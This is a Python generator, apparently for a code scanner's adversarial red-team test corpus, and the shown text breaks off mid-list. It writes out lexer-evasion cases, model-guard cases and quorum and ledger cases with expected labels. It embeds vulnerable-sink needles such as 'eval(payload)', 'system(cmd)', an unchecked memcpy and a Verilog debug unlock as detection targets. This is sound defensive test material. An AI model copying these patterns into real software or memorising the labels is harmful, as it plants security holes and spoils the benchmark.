#!/usr/bin/env python3
# SPDX-License-Identifier: MIT OR Apache-2.0
# Copyright (c) 2026 RISCON Co., Ltd. and Vericull Contributors
"""Deterministic generator of corpus/adversarial-redteam-512.v1.json (Phase 5).

512 pre-committed adversarial red-team cases across 12 security strata:
  - 352 core 3-runtime cases (C++17 native + Python + JS):
      288 non-blind-spot + 64 honest by-design documented_blind_spots (32 FN, 32 FP)
  - 160 suite & SARIF 2.1.0 2-runtime cases (Python + JS):
      32 Audit Gate (N8 micro-dollar), 32 Arena, 32 RTL Verilog, 64 SARIF 2.1.0 strict admission

LABEL POLICY: Pure Python stdlib only. Never imports, loads, or calls any Vericull engine
or module. Every expected_detect, expected_outcome, and calibration ground-truth label is
derived strictly from language specifications, exact arithmetic, and published contracts.
Committed to git BEFORE any Phase 5 evaluator executes against it.

Usage:
    python3 -I tools/build_redteam_512_corpus.py            # write dataset
    python3 -I tools/build_redteam_512_corpus.py --verify   # verify byte-identical rebuild
    python3 -I tools/build_redteam_512_corpus.py --check    # alias for --verify
"""
from __future__ import annotations

import hashlib
import json
import math
import struct
import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[1]
OUT = ROOT / "corpus" / "adversarial-redteam-512.v1.json"
SCHEMA = "vericull.adversarial-redteam-512.v1"
GENERATED_ON = "2026-11-23"

CORE_RT = ["native", "python", "js"]
SUITE_RT = ["python", "js"]
C, CPP, RUST, GO, JS, VERILOG = 1, 2, 3, 4, 5, 6
NAN, INF, NINF = "NaN", "Infinity", "-Infinity"
ACTIONS = ["ACTION_CULL", "ACTION_QUARANTINE", "ACTION_ESCALATE"]
MODEL_NOTE = "default released 64-tree model (native/vericull-gbdt-v4.json)"
Z95 = 1.959964

CATEGORIES: list[tuple[str, int, str]] = [
    ("comment_splice_and_nested_evasion", 32,
     "expected_detect is true when the primary needle is live code under language comment/splice rules"),
    ("string_char_raw_and_unicode_evasion", 32,
     "expected_detect is true when the primary needle is live code and not string/char/raw literal text"),
    ("lexer_ambiguity_and_verilog_evasion", 32,
     "expected_detect is true when the needle is live code or the buffer must be held as lexically ambiguous"),
    ("gbdt_finite_dag_and_r315_guards", 32,
     "expected_detect is true when the model or feature input is malformed and must be rejected"),
    ("gbdt_calibration_stratified_probes", 64,
     "stratified probability calibration probes across 4 probability strata with SplitMix64 Bernoulli ground-truth labels"),
    ("wilson_quorum_and_stage_v2_boundaries", 32,
     "expected_detect is true when dynamic evidence is invalid or insufficient and must be rejected or capped"),
    ("benign_clean_core_controls", 64,
     "expected_detect is always false: clean core sweep, GBDT, and adjudication controls"),
    ("suite_audit_microdollar_redteam", 32,
     "expected_detect is true when an adversarial ledger/micro-dollar condition must withhold gold or cull"),
    ("suite_arena_bypass_redteam", 32,
     "expected_detect is true when an adversarial trial trace must flag bypass, unscored canary, or flaky containment"),
    ("suite_rtl_verilog_redteam", 32,
     "expected_detect is true when an adversarial Verilog RTL input violates invariants, module uniqueness, or quorum"),
    ("sarif210_strict_admission_redteam", 64,
     "expected_detect is true when a malformed, incomplete, or unanchored SARIF log must be rejected under OASIS SARIF 2.1.0"),
    ("documented_blind_spots", 64,
     "expected_detect is semantic truth; the lexical engine is documented to miss all 64 cases (32 FN, 32 FP) by design"),
]

CASES: list[dict[str, Any]] = []


def f32(x: float) -> float:
    return struct.unpack("f", struct.pack("f", float(x)))[0]


def splitmix64_next(state: int) -> tuple[int, float]:
    state = (state + 0x9E3779B97F4A7C15) & 0xFFFFFFFFFFFFFFFF
    z = state
    z = ((z ^ (z >> 30)) * 0xBF58476D1CE4E5B9) & 0xFFFFFFFFFFFFFFFF
    z = ((z ^ (z >> 27)) * 0x94D049BB133111EB) & 0xFFFFFFFFFFFFFFFF
    z = (z ^ (z >> 31)) & 0xFFFFFFFFFFFFFFFF
    return state, (z >> 11) * (1.0 / (1 << 53))


def add(cat: int, kind: str, title: str, inp: dict[str, Any], detect: bool, outcome: str,
        basis: str, blind: str = "", extra: dict[str, Any] | None = None) -> None:
    name = CATEGORIES[cat - 1][0]
    seq = sum(1 for c in CASES if c["category"] == name) + 1
    tier = "sarif" if kind == "sarif" else ("suite" if kind in ("audit", "arena", "rtl") else "core")
    case: dict[str, Any] = {
        "id": f"RT-{cat:02d}-{seq:02d}",
        "category": name,
        "kind": kind,
        "tier": tier,
        "runtimes": SUITE_RT if tier in ("suite", "sarif") else CORE_RT,
        "title": title,
        "input": inp,
        "expected_detect": bool(detect),
        "expected_outcome": outcome,
        "ground_truth": basis,
    }
    if blind:
        case["documented_blind_spot"] = True
        case["by_design_engine_behavior"] = blind
    if extra:
        case.update(extra)
    CASES.append(case)


def claim(needle: str, absent: int = 0, hint: int | None = None) -> dict[str, Any]:
    c: dict[str, Any] = {"needle": needle, "span_start": 0, "span_end": 0, "must_be_absent": absent}
    if hint is not None:
        c["lang_hint"] = hint
    return c


def sat(bits: list[bool]) -> str:
    return "SAT:" + ",".join("1" if b else "0" for b in bits)


def sweep_case(cat: int, title: str, lang: int, source: str, needle: str, live: bool, basis: str,
               absent: int = 0, hint: int | None = None, blind: str = "") -> None:
    satisfied = (not live) if absent else live
    add(cat, "sweep", title, {"lang": lang, "source": source, "claims": [claim(needle, absent, hint)]},
        live, sat([satisfied]), basis, blind)


def record(cid: str, path: str, lang: int, source: str, claims: list[dict[str, Any]],
           passes: int, attempts: int, mask: int, inv: int = 0,
           s3: int | None = None, s4: int | None = None) -> dict[str, Any]:
    rec: dict[str, Any] = {
        "case_id": cid,
        "file_path": path,
        "vuln_class": "CWE-787",
        "language": lang,
        "source_snippet": source,
        "claims": claims,
        "repro_passes": passes,
        "repro_attempts": attempts,
        "has_static_invariant": inv,
        "stage_mask": mask,
        "telemetry": {"confidence": 0.5, "severity": "high"},
    }
    if s3 is not None:
        rec["s3_passes"] = s3
    if s4 is not None:
        rec["s4_passes"] = s4
    return rec


def leaf(w: Any) -> dict[str, Any]:
    return {"si": [0], "sc": [0.0], "lc": [-1], "rc": [-1], "bw": [w]}


def split(thr: Any, lw: Any, rw: Any, feat: int = 0) -> dict[str, Any]:
    return {"si": [feat, 0, 0], "sc": [thr, 0.0, 0.0], "lc": [1, -1, -1], "rc": [2, -1, -1], "bw": [0.0, lw, rw]}


def tree_raw(si: list[int], lc: list[int], rc: list[int]) -> dict[str, Any]:
    n = len(lc)
    return {"si": si, "sc": [0.5] * n, "lc": lc, "rc": rc, "bw": [0.25] * n}


def sigmoid_f32(logit: float) -> float:
    return f32(1.0 / (1.0 + math.exp(-float(f32(logit)))))


def sigmoid_action(logit: float) -> str:
    p = sigmoid_f32(logit)
    assert abs(p - 0.30) > 1e-4 and abs(p - 0.70) > 1e-4, f"logit {logit} too close to band boundary"
    return ACTIONS[2 if p >= 0.70 else (1 if p >= 0.30 else 0)]


def wilson_lo(k: int, n: int) -> float:
    if n <= 0 or k <= 0:
        return 0.0
    p = k / n
    z2 = Z95 * Z95
    denom = 1.0 + z2 / n
    center = (p + z2 / (2.0 * n)) / denom
    margin = Z95 * math.sqrt(p * (1.0 - p) / n + z2 / (4.0 * n * n)) / denom
    return max(0.0, center - margin)


def quorum(k: int | None, n: int) -> bool:
    if k is None:
        return False
    lo = wilson_lo(k, n)
    assert abs(lo - 0.5) > 5e-3, f"quorum ({k},{n}) too close to 0.50"
    return n >= 4 and lo >= 0.5


def spec_adjudicate(passes: int, attempts: int, s3: int | None, s4: int | None, mask: int, kind: str, inv: int) -> str:
    if passes > attempts or attempts > 100000 or passes > 100000:
        return "REJECT"
    if (s3 is not None and s3 > passes) or (s4 is not None and s4 > passes):
        return "REJECT"
    if s3 is not None and s4 is not None and s4 > s3:
        return "REJECT"
    anchor = kind in ("pos", "both")
    if (mask & 16) and quorum(s4, attempts) and anchor:
        stage = 4
    elif (mask & 8) and quorum(s3, attempts) and anchor:
        stage = 3
    elif (mask & 4) or ((mask & 24) and passes > 0):
        stage = 2
    elif mask & 2:
        stage = 1
    elif mask & 1:
        stage = 0
    else:
        stage = -1
    if stage == 4:
        verdict = "DETERMINISTIC_IMPACT"
    elif passes > 0 and stage >= 1:
        verdict = "FLAKY_FAULT"
    elif inv and kind == "both":
        verdict = "STATIC_INVARIANT"
    else:
        verdict = "QUARANTINED_HOLD"
    return f"{verdict}/S{stage}"


# ---------------------------------------------------------------------------
# Cat 1 (32): comment, backslash-newline splice, CRLF splice, Rust nested comments
# ---------------------------------------------------------------------------
C1_POS = ["memcpy(dst, src, n);", "strcpy(out, inp);"]
C1_ABS = ["if (n > cap) return -1;", "if (len >= max_len) abort();"]
C1_TPL = [
    ("C // comment spliced via backslash-LF", C, lambda x: "int f(void){\n// note \\\n" + x + "\nreturn 0;\n}\n", False,
     "C phase-2 splicing extends the // comment over the next line"),
    ("C // comment spliced via backslash-CRLF", C, lambda x: "int f(void){\r\n// crlf \\\r\n" + x + "\r\nreturn 0;\r\n}\r\n", False,
     "C phase-2 splicing handles backslash-CRLF and masks the next line"),
    ("C // double-spliced comment over two lines", C, lambda x: "int f(void){\n// a \\\n// b \\\n" + x + "\nreturn 0;\n}\n", False,
     "two consecutive line splices keep the third line inside the // comment"),
    ("C // comment ending without trailing backslash", C, lambda x: "int f(void){\n// win C:\\tmp\\log\n" + x + "\nreturn 0;\n}\n", True,
     "newline ends the // comment when not preceded by a backslash"),
    ("C /* */ block comment masks needle", C, lambda x: "int f(void){\n/* old\n" + x + "\nend */\nreturn 0;\n}\n", False,
     "bytes inside /* */ are comment text"),
    ("C++ active code immediately after block comment", CPP, lambda x: "void g(){/* c // d */ " + x + "}\n", True,
     "// inside /* */ does not prevent */ from closing the comment"),
    ("Rust 3-deep nested block comment masks needle", RUST, lambda x: "fn f(){\n/* a /* b /* c */ " + x + " */ d */\n}\n", False,
     "Rust block comments nest; depth remains >0 at the needle"),
    ("Rust closed 2-deep nested comment before live code", RUST, lambda x: "fn f(){\n/* a /* b */ c */ " + x + "\n}\n", True,
     "matching nested */ pairs return depth to 0 before the needle"),
]
for title, lang, tpl, live, basis in C1_TPL:
    for n in C1_POS:
        sweep_case(1, title + " (pos)", lang, tpl(n), n, live, basis, absent=0)
    for n in C1_ABS:
        sweep_case(1, title + " (abs)", lang, tpl(n), n, live, basis, absent=1)

# ---------------------------------------------------------------------------
# Cat 2 (32): strings, char literals, C++ raw strings, Rust raw, Go raw, JS templates & U+2028
# ---------------------------------------------------------------------------
C2_SINKS = ["eval(payload)", "system(cmd)", "memcpy(dst,src,n)", "exec(args)"]
C2_TPL = [
    ("C char literal quote delimiter does not open string", C, lambda x: "int f(){char q='\"'; " + x + "; return 0;}\n", True,
     "single-quoted double-quote char literal does not start a string"),
    ("C escaped quote keeps needle inside string", C, lambda x: 'int f(){const char *s="a\\" ' + x + ' \\"b"; return 0;}\n', False,
     "escaped quotes remain inside the double-quoted string"),
    ("C++11 custom raw string delimiter masks needle", CPP, lambda x: 'void f(){const char *s=R"tag(") ' + x + ' )tag";}\n', False,
     "C++11 raw string ends only at matching )tag\""),
    ("C++11 raw string closed before live needle", CPP, lambda x: 'void f(){const char *s=R"k(x)k"; ' + x + ';}\n', True,
     "raw string closes at )k\" and the following statement is live code"),
    ("Rust r##\"...\"## raw string masks needle", RUST, lambda x: 'fn f(){let s=r##" "# ' + x + ' "##;}\n', False,
     "Rust raw string with two hashes closes only at \"##"),
    ("Go backtick raw string masks needle across lines", GO, lambda x: "func f(){s:=`a\\\n" + x + "\n`; _=s}\n", False,
     "Go raw backtick string has no escape sequences and spans newlines"),
    ("JS U+2028 ends // comment before live code", JS, lambda x: "function f(){// note\u2028" + x + ";}\n", True,
     "ECMA-262 U+2028 Line Separator terminates // line comments"),
    ("JS U+2029 ends // comment before live code", JS, lambda x: "function f(){// note\u2029" + x + ";}\n", True,
     "ECMA-262 U+2029 Paragraph Separator terminates // line comments"),
]
for title, lang, tpl, live, basis in C2_TPL:
    for n in C2_SINKS:
        sweep_case(2, title, lang, tpl(n), n, live, basis)

# ---------------------------------------------------------------------------
# Cat 3 (32): JS template regex ambiguity (8), Verilog escaped/directive (16), lang_hint guard (8)
# ---------------------------------------------------------------------------
C3_REGEX = [
    "const out = `${/foo+bar/.test(x)}`;\n",
    "const out = `${ x.replace(/a\\/b/g, y) }`;\n",
    "const out = `${ (re = /tok/, 1) }`;\n",
    "const out = `${ [/pat/, 3].length }`;\n",
]
for i, form in enumerate(C3_REGEX):
    for absent in (0, 1):
        needle = "el.innerHTML = out;" if not absent else "sanitizeHtml(out);"
        src = form + "el.innerHTML = out;\n"
        add(3, "adjudicate", f"JS template regex ambiguity #{i} ({'abs' if absent else 'pos'})",
            {"record": record(f"RT-AMB-{i}-{absent}", "web/view.js", JS, src, [claim(needle, absent)], 0, 0, 1),
             "model_note": MODEL_NOTE},
            True, "QUARANTINED_HOLD/S-1/AMBIG",
            "ABI 402 holds regex-ambiguous JS template substitutions as QUARANTINED_HOLD/S-1/AMBIG")

C3_VSINKS = ["assign key_out = key_reg;", "assign dbg_unlock = 1'b1;"]
C3_VERILOG = [
    ("Verilog escaped id ending in /*", lambda x: "module m;\nwire \\bus/* ;\n" + x + "\nendmodule\n", True,
     "IEEE 1364 escaped identifier runs to whitespace; /* is part of identifier"),
    ("Verilog escaped id then later real comment", lambda x: "module m;\nwire \\bus/* ;\n" + x + "\n/* c */\nendmodule\n", True,
     "/* in escaped id is not a comment; later /* c */ is separate"),
    ("Verilog escaped id ending in //", lambda x: "module m;\nwire \\sig// ; " + x + "\nendmodule\n", True,
     "// inside escaped identifier does not open a line comment"),
    ("Verilog escaped id closed before /* */ comment", lambda x: "module m;\nwire \\bus ; /* " + x + " */\nendmodule\n", False,
     "whitespace terminates escaped id before block comment"),
    ("Verilog backtick define/undef not template", lambda x: "`define X 1\nmodule m;\n" + x + "\nendmodule\n`undef X\n", True,
     "backtick starts directives in Verilog, not template strings"),
    ("Verilog timescale 1ns/1ps before live code", lambda x: "`timescale 1ns/1ps\nmodule m;\n" + x + "\nendmodule\n", True,
     "single slash in timescale is not a comment"),
    ("Verilog // comment on directive line", lambda x: "module m;\n`ifdef SYN // " + x + "\n`endif\nendmodule\n", False,
     "// on directive line comments out the needle"),
    ("Verilog include string closed before code", lambda x: '`include "h.vh"\nmodule m;\n' + x + "\nendmodule\n", True,
     "include filename string ends before module body"),
]
for title, tpl, live, basis in C3_VERILOG:
    for n in C3_VSINKS:
        sweep_case(3, title, VERILOG, tpl(n), n, live, basis)

for trusted, tname in ((0, "AUTO"), (C, "C")):
    for n in C2_SINKS[:2]:
        sweep_case(3, f"lang_hint=7 cannot override // comment ({tname})", trusted,
                   "// " + n + "\nint z;\n", n, False, "claim lang_hint>=7 maps to AUTO, never record grammar", hint=7)
        sweep_case(3, f"lang_hint=7 cannot override string literal ({tname})", trusted,
                   'const char *p = "' + n + '";\n', n, False, "claim lang_hint>=7 maps to AUTO, never record grammar", hint=7)

# ---------------------------------------------------------------------------
# Cat 4 (32): GBDT finite, DAG, R3-15 reachability, boundary & overflow guards
# ---------------------------------------------------------------------------
F4 = [0.25, 0.5, 0.75, 1.0]
REJ = "VC-R02 strict finite and tree-reachability guard in include/vericull_core.h: must reject"
BND = "binary32 logistic action band: <0.30 ACTION_CULL, [0.30,0.70) ACTION_QUARANTINE, >=0.70 ACTION_ESCALATE"


def gbdt_case(cat: int, title: str, trees: list[dict[str, Any]], base: Any, feats: list[Any],
              outcome: str, basis: str, detect: bool | None = None, extra: dict[str, Any] | None = None) -> None:
    add(cat, "gbdt", title, {"trees": trees, "base_score_logit": base, "features": feats},
        (outcome == "REJECT") if detect is None else detect, outcome, basis, extra=extra)


C4_REJECTS = [
    ("feature[0] NaN", [split(0.5, -1.0, 1.0)], 0.0, [NAN, 0.5, 0.75, 1.0]),
    ("feature[1] +Inf", [split(0.5, -1.0, 1.0)], 0.0, [0.25, INF, 0.75, 1.0]),
    ("feature[2] -Inf", [split(0.5, -1.0, 1.0)], 0.0, [0.25, 0.5, NINF, 1.0]),
    ("split threshold NaN", [split(NAN, -1.0, 1.0)], 0.0, F4),
    ("split threshold +Inf", [split(INF, -1.0, 1.0)], 0.0, F4),
    ("split threshold -Inf", [split(NINF, -1.0, 1.0)], 0.0, F4),
    ("base logit NaN", [leaf(0.5)], NAN, F4),
    ("base logit +Inf", [leaf(0.5)], INF, F4),
    ("base logit -Inf", [leaf(0.5)], NINF, F4),
    ("unvisited leaf weight NaN", [split(0.5, NAN, 1.0)], 0.0, [0.9, 0.5, 0.75, 1.0]),
    ("leaf weight +Inf", [leaf(INF)], 0.0, F4),
    ("leaf weight -Inf", [leaf(NINF)], 0.0, F4),
    ("root self-cycle", [tree_raw([0], [0], [0])], 0.0, F4),
    ("2-node cycle", [tree_raw([0, 0, 0], [1, 0, -1], [2, 2, -1])], 0.0, F4),
    ("shared child from root", [tree_raw([0, 0], [1, -1], [1, -1])], 0.0, F4),
    ("diamond DAG shared leaves", [tree_raw([0, 0, 0, 0, 0], [1, 3, 3, -1, -1], [2, 4, 4, -1, -1])], 0.0, F4),
    ("R3-15 disconnected unreachable leaf", [tree_raw([0, 0], [-1, -1], [-1, -1])], 0.0, F4),
    ("R3-15 disconnected cyclic component", [tree_raw([0, 0], [-1, 1], [-1, 1])], 0.0, F4),
    ("R3-15 disconnected 2-node chain", [tree_raw([0, 0, 0], [-1, 2, -1], [-1, 2, -1])], 0.0, F4),
    ("split feature index == num_features", [split(0.5, -1.0, 1.0, feat=4)], 0.0, F4),
    ("negative split feature index", [split(0.5, -1.0, 1.0, feat=-1)], 0.0, F4),
    ("child index out of range", [tree_raw([0, 0, 0], [5, -1, -1], [2, -1, -1])], 0.0, F4),
    ("half-leaf left=-1 right=1", [tree_raw([0, 0], [-1, -1], [1, -1])], 0.0, F4),
    ("half-leaf left=1 right=-1", [tree_raw([0, 0], [1, -1], [-1, -1])], 0.0, F4),
    ("zero-node tree", [{"si": [], "sc": [], "lc": [], "rc": [], "bw": []}], 0.0, F4),
    ("threshold binary64 finite but binary32 Inf", [split(1e39, -1.0, 1.0)], 0.0, F4),
    ("binary32 sum overflow across two leaves", [leaf(3.0e38), leaf(3.0e38)], 0.0, F4),
]
for title, trs, base, feats in C4_REJECTS:
    gbdt_case(4, title, trs, base, feats, "REJECT", REJ)
for logit in (0.85, 0.84, -0.84, -0.85, 0.0):
    gbdt_case(4, f"decision band boundary logit={logit}", [leaf(logit)], 0.0, F4, sigmoid_action(logit), BND, detect=False)

# ---------------------------------------------------------------------------
# Cat 5 (64): Stratified GBDT Calibration Probes (4 strata x 16 = 64)
# Deterministic SplitMix64 Bernoulli labels sampled from analytical true prob p = sigmoid_f32(logit)
# ---------------------------------------------------------------------------
STRATA = [
    ("stratum_1_cull_0.06_0.24", [0.06 + 0.012 * i for i in range(16)]),
    ("stratum_2_quar_lo_0.34_0.47", [0.34 + 0.0085 * i for i in range(16)]),
    ("stratum_3_quar_hi_0.53_0.66", [0.53 + 0.0085 * i for i in range(16)]),
    ("stratum_4_esc_0.76_0.94", [0.76 + 0.012 * i for i in range(16)]),
]
rng_state = 0x5643503500000512
for s_idx, (sname, probs) in enumerate(STRATA):
    for j, target_p in enumerate(probs):
        logit_val = f32(math.log(target_p / (1.0 - target_p)))
        # Split logit cleanly across a 2-tree ensemble whose leaf sum equals logit_val in f32
        w1 = f32(round(logit_val * 0.6, 5))
        w2 = f32(logit_val - w1)
        exact_logit = f32(w1 + w2)
        true_p = sigmoid_f32(exact_logit)
        rng_state, u = splitmix64_next(rng_state)
        y_label = 1 if u < true_p else 0
        f0 = round(0.1 + 0.05 * j, 4)
        f1 = round(0.85 - 0.04 * j, 4)
        # Tree 1 takes left if f0 < f0+0.1 (always true -> w1); Tree 2 takes right if f1 >= f1-0.1 (always true -> w2)
        t1 = split(f32(f0 + 0.1), w1, f32(-w1), feat=0)
        t2 = split(f32(f1 - 0.1), f32(-w2), w2, feat=1)
        feats = [f32(f0), f32(f1), f32(0.25 * (s_idx + 1)), f32(0.01 * (j + 1))]
        gbdt_case(
            5,
            f"calibration probe {sname} #{j + 1:02d} (p={true_p:.4f}, y={y_label})",
            [t1, t2],
            0.0,
            feats,
            sigmoid_action(exact_logit),
            "2-tree deterministic calibration probe; Bernoulli label y sampled at analytical f32 sigmoid probability",
            detect=bool(y_label),
            extra={
                "calib_stratum": sname,
                "calib_true_prob": round(float(true_p), 7),
                "calib_label": y_label,
                "calib_expected_logit_f32": round(float(exact_logit), 7),
            },
        )

# ---------------------------------------------------------------------------
# Cat 6 (32): Wilson 95% quorum and stage-evidence v2 boundaries
# ---------------------------------------------------------------------------
ADJ_SRC = ("int parse_pkt(const unsigned char *src, unsigned n) {\n    unsigned char dst[64];\n"
           "    memcpy(dst, src, n);\n    return dst[0];\n}\n")
ADJ_POS = "memcpy(dst, src, n);"
ADJ_ABS = "if (n > sizeof(dst)) return -1;"


def adj_case(cat: int, title: str, passes: int, attempts: int, s3: int | None, s4: int | None,
             mask: int = 31, kind: str = "pos", inv: int = 0, clean: bool = False) -> None:
    cls = {"pos": [claim(ADJ_POS)], "abs": [claim(ADJ_ABS, 1)], "both": [claim(ADJ_POS), claim(ADJ_ABS, 1)]}[kind]
    seq = sum(1 for c in CASES if c["kind"] == "adjudicate")
    outcome = spec_adjudicate(passes, attempts, s3, s4, mask, kind, inv)
    add(cat, "adjudicate", title,
        {"record": record(f"RT-ADJ-{seq:03d}", "src/net/pkt.c", C, ADJ_SRC, cls, passes, attempts, mask, inv, s3, s4),
         "model_note": MODEL_NOTE},
        not clean, outcome,
        "ABI 402 issuance rule with Wilson 95% lower bound (z=1.959964); quorum requires attempts>=4 and lo>=0.50")


C6_SPECS = [
    ("Wilson 3/4 below quorum", 3, 4, 3, 3, 31, "pos", 0, False),
    ("Wilson 5/6 below quorum", 5, 6, 5, 5, 31, "pos", 0, False),
    ("Wilson 2/8 below quorum", 2, 8, 2, 2, 31, "pos", 0, False),
    ("Wilson 6/8 below quorum", 6, 8, 6, 6, 31, "pos", 0, False),
    ("Wilson 7/10 below quorum", 7, 10, 7, 7, 31, "pos", 0, False),
    ("attempts<4: 3/3", 3, 3, 3, 3, 31, "pos", 0, False),
    ("attempts<4: 2/2", 2, 2, 2, 2, 31, "pos", 0, False),
    ("attempts<4: 1/1", 1, 1, 1, 1, 31, "pos", 0, False),
    ("0/8 passes claiming S4", 0, 8, 0, 0, 31, "pos", 0, False),
    ("0/0 trials claiming S4", 0, 0, None, None, 31, "pos", 0, False),
    ("impossible passes 5 > attempts 4", 5, 4, 4, 4, 31, "pos", 0, False),
    ("impossible passes 9 > attempts 8", 9, 8, 8, 8, 31, "pos", 0, False),
    ("impossible s4 5 > passes 4", 4, 4, 4, 5, 31, "pos", 0, False),
    ("impossible s4 5 > s3 4", 6, 6, 4, 5, 31, "pos", 0, False),
    ("impossible s3 5 > passes 4", 4, 6, 5, 4, 31, "pos", 0, False),
    ("attempts above 100000 cap", 100001, 100001, 100001, 100001, 31, "pos", 0, False),
    ("absence-only 4/4 capped at S2", 4, 4, 4, 4, 31, "abs", 0, False),
    ("absence-only 9/10 capped at S2", 9, 10, 9, 9, 31, "abs", 0, False),
    ("absence-only 6/6 capped at S2", 6, 6, 6, 6, 31, "abs", 0, False),
    ("absence-only static invariant blocked", 0, 0, None, None, 31, "abs", 1, False),
    ("s4 absent certifies S3 only", 4, 4, 4, None, 31, "pos", 0, False),
    ("s3 & s4 absent caps 6/6 at S2", 6, 6, None, None, 31, "pos", 0, False),
    ("per-stage s4 3/8 demotes to S3", 8, 8, 8, 3, 31, "pos", 0, False),
    ("per-stage s3 3/8 demotes to S2", 8, 8, 3, 3, 31, "pos", 0, False),
    ("stage bit 4 clear caps at S3", 6, 6, 6, 6, 15, "pos", 0, False),
    ("stage bits 3&4 clear caps at S2", 6, 6, 6, 6, 7, "pos", 0, False),
    ("Wilson 4/4 quorum S4", 4, 4, 4, 4, 31, "pos", 0, True),
    ("Wilson 6/6 quorum S4", 6, 6, 6, 6, 31, "pos", 0, True),
    ("Wilson 9/10 quorum S4", 9, 10, 9, 9, 31, "pos", 0, True),
    ("Wilson 7/8 quorum S4", 7, 8, 7, 7, 31, "pos", 0, True),
    ("s4 4/4 with s3 absent certifies S4", 4, 4, None, 4, 31, "pos", 0, True),
    ("static invariant pos+abs 0/0", 0, 0, None, None, 1, "both", 1, True),
]
for spec in C6_SPECS:
    adj_case(6, *spec)

# ---------------------------------------------------------------------------
# Cat 7 (64): Benign clean core controls (24 sweep + 20 gbdt + 20 adjudicate)
# ---------------------------------------------------------------------------
BENIGN_LANGS = [
    (C, "int f{i}(char *d, const char *s, unsigned n){{ memcpy(d, s, n); return {i}; }}\n", "memcpy(d, s, n);", "if (n > cap) return -1;"),
    (CPP, "void f{i}(std::vector<char>& v, const char* s, size_t n){{ std::memcpy(v.data(), s, n); /* {i} */ }}\n", "std::memcpy(v.data(), s, n);", "v.resize(n);"),
    (RUST, "fn f{i}(d: &mut [u8], s: &[u8]){{ d.copy_from_slice(s); let _ = {i}; }}\n", "d.copy_from_slice(s);", "assert_eq!(d.len(), s.len());"),
    (GO, "func f{i}(d, s []byte){{ copy(d, s); _ = {i} }}\n", "copy(d, s)", "if len(d) < len(s) {{"),
    (JS, "function f{i}(el, h){{ el.innerHTML = h; return {i}; }}\n", "el.innerHTML = h;", "DOMPurify.sanitize(h)"),
    (VERILOG, "module m{i}(input a, output b); assign b = a; endmodule\n", "assign b = a;", "assign dbg = a;"),
]
for lang, tpl, pos, absn in BENIGN_LANGS:
    for i in (1, 2):
        add(7, "sweep", f"clean anchored finding lang={lang} v{i}", {"lang": lang, "source": tpl.format(i=i), "claims": [claim(pos)]},
            False, sat([True]), "clean active code without evasion")
        add(7, "sweep", f"clean anchor + absence lang={lang} v{i}",
            {"lang": lang, "source": tpl.format(i=i + 10), "claims": [claim(pos), claim(absn, 1)]},
            False, sat([True, True]), "clean active anchor and satisfied absence claim")

for k in range(20):
    lg = f32(-2.2 + 0.23 * k)
    if abs(sigmoid_f32(lg) - 0.30) < 0.02 or abs(sigmoid_f32(lg) - 0.70) < 0.02:
        lg = f32(lg + 0.25)
    gbdt_case(7, f"clean GBDT control #{k + 1:02d}", [split(0.5, f32(lg), f32(-lg), feat=k % 4)], 0.0,
              [0.1, 0.2, 0.3, 0.4], sigmoid_action(lg), BND, detect=False)

for k in range(20):
    n = 4 + (k % 12)
    p = n
    adj_case(7, f"clean S4 adjudicate control #{k + 1:02d} ({p}/{n})", p, n, p, p, mask=31, kind="both", inv=1, clean=True)

# ---------------------------------------------------------------------------
# Cat 8 (32): Suite Audit Gate micro-dollar red-team (24 adversarial + 8 clean)
# ---------------------------------------------------------------------------
TOKEN = "CFO_APPROVAL_OK"
HELD = "CALLER_REPORTED_BREACH_SPANS_CORROBORATED"
GOLD = "GOLD_VERIFIED_VIOLATION"
CULLED = "CULLED_FABRICATED_CITATION"
AB = "exact micro-dollar Audit Gate contract requires unique record, single valid amount_usd equal to committed amount, and absent named approval; "


def led(line: str, extra: str = "", eid: str = "EVT-900") -> str:
    return f"id={eid} actor=ops\n{line}\nstatus=committed\n{extra}"


def audit_case(cat: int, title: str, ledger_txt: str, anchor: str, committed: Any, outcome: str,
               basis: str, limit: Any = 100000, token: str | None = TOKEN, detect: bool = True, eid: str = "EVT-900") -> None:
    ev: dict[str, Any] = {
        "event_id": eid,
        "edition_slug": "redteam-512",
        "ledger_excerpt": ledger_txt,
        "claims": [claim(anchor), claim(TOKEN, 1)],
        "delegation_limit_usd": limit,
        "committed_amount_usd": committed,
        "policy_invariant": 0,
    }
    if token is not None:
        ev["required_approval_token"] = token
    add(cat, "audit", title, {"payload": {"decision_events": [ev]}}, detect, outcome, basis)


C8_ADV = [
    ("repeated amount_usd in same record", led("amount_usd=250000.00 dest=a1; amount_usd=1.00"), "amount_usd=250000.00", 250000, HELD, AB + "repeated amount", 100000, TOKEN),
    ("trailing letter in amount", led("amount_usd=250000.00x dest=a2;"), "amount_usd=250000.00", 250000, HELD, AB + "non-decimal suffix", 100000, TOKEN),
    ("amount mismatch 2500 vs 250000", led("amount_usd=2500.00 dest=a3;"), "amount_usd=2500.00", 250000, HELD, AB + "numeric mismatch", 100000, TOKEN),
    ("13 integral digits out of range", led("amount_usd=1000000000000.00 dest=a4;"), "amount_usd=1000000000000.00", 1000000000000, HELD, AB + "13 integral digits", 100000, TOKEN),
    ("binary64 rounding trap 999999999999.999999", led("amount_usd=999999999999.999999 dest=a5;"), "amount_usd=999999999999.999999", 999999999999.999999, HELD, AB + "binary64 overflow rounding", 100000, TOKEN),
    ("7 fractional digits exceed micro-dollar", led("amount_usd=250000.0000001 dest=a6;"), "amount_usd=250000.0000001", 250000.0000001, HELD, AB + "7 fractional digits", 100000, TOKEN),
    ("missing required approval token", led("amount_usd=250000.00 dest=a7;"), "amount_usd=250000.00", 250000, HELD, AB + "unbound policy", 100000, None),
    ("approval present in active ledger", led("amount_usd=250000.00 dest=a8;", "approval=CFO_APPROVAL_OK\n"), "amount_usd=250000.00", 250000, CULLED, "absence claim false", 100000, TOKEN),
    ("fabricated amount citation", led("amount_usd=1200.00 dest=a9;"), "amount_usd=250000.00", 250000, CULLED, "cited amount absent", 100000, TOKEN),
    ("duplicate record id=EVT-900", led("amount_usd=250000.00 dest=a10;", "id=EVT-900 actor=ops\nstatus=void\n"), "amount_usd=250000.00", 250000, HELD, AB + "duplicate id", 100000, TOKEN),
    ("amount in different record EVT-901", "id=EVT-900 actor=ops\nstatus=committed\nid=EVT-901 actor=ops\namount_usd=250000.00 dest=a11;\n", "amount_usd=250000.00", 250000, HELD, AB + "cross-record amount", 100000, TOKEN),
